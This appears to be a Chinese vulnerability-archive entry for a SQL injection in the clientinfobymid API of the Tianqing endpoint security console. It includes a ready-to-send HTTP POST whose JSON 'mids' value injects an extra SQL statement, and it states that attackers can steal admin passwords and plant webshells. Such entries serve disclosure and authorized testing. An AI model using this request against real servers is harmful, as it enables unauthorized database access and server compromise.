---
title: 天擎终端安全管理系统clientinfobymid方法存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 天擎终端安全管理系统
published: '2025-09-02'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10117.html
biupoc_url: https://poc.biu.life/ti/0utXu52RbtSR5JyXUi69yXIQTr1tprdzYvm9GFO0xWVOtfDzVg2np7CJYGC5YE6TB3jJJxy64DiNHI8gaRqn3ZoOagqlkHJ8Wv-o5jvvibd7UWgi04zuug1rWWP4vdztFhqo
references:
- https://www.ddpoc.com/DVB-2025-10117.html
- https://stack.chaitin.com/poc/detail/3216
- https://stack.chaitin.com/poc/detail/3217
- https://blog.csdn.net/luochen2436/article/details/135295562
- https://github.com/zan8in/pocwiki
- https://0x20h.com/p/a062.html
---

# 天擎终端安全管理系统clientinfobymid方法存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0utXu52RbtSR5JyXUi69yXIQTr1tprdzYvm9GFO0xWVOtfDzVg2np7CJYGC5YE6TB3jJJxy64DiNHI8gaRqn3ZoOagqlkHJ8Wv-o5jvvibd7UWgi04zuug1rWWP4vdztFhqo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：天擎终端安全管理系统
- **收录日期**：2025-09-02
- **PoC 状态**：Public

## 描述

奇安信天擎终端安全管理系统控制台clientinfobymid接口处存在SQL注入漏洞，攻击者除了可以利用 该SQL注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。

## PoC

```http
POST /api/terminal/clientinfobymid HTTP/1.1
Content-Type: application/x-www-form-urlencoded

{"mids":{"1 ,:mid_1);select 'aaa' -- aa":"","1":1}}
```

独立文件：[`pocs/2025/2025_天擎终端安全管理系统clientinfobymid方法存在sql注入漏洞.http`](../../pocs/2025/2025_天擎终端安全管理系统clientinfobymid方法存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2025-10117.html
- https://stack.chaitin.com/poc/detail/3216
- https://stack.chaitin.com/poc/detail/3217
- https://blog.csdn.net/luochen2436/article/details/135295562
- https://github.com/zan8in/pocwiki
- https://0x20h.com/p/a062.html
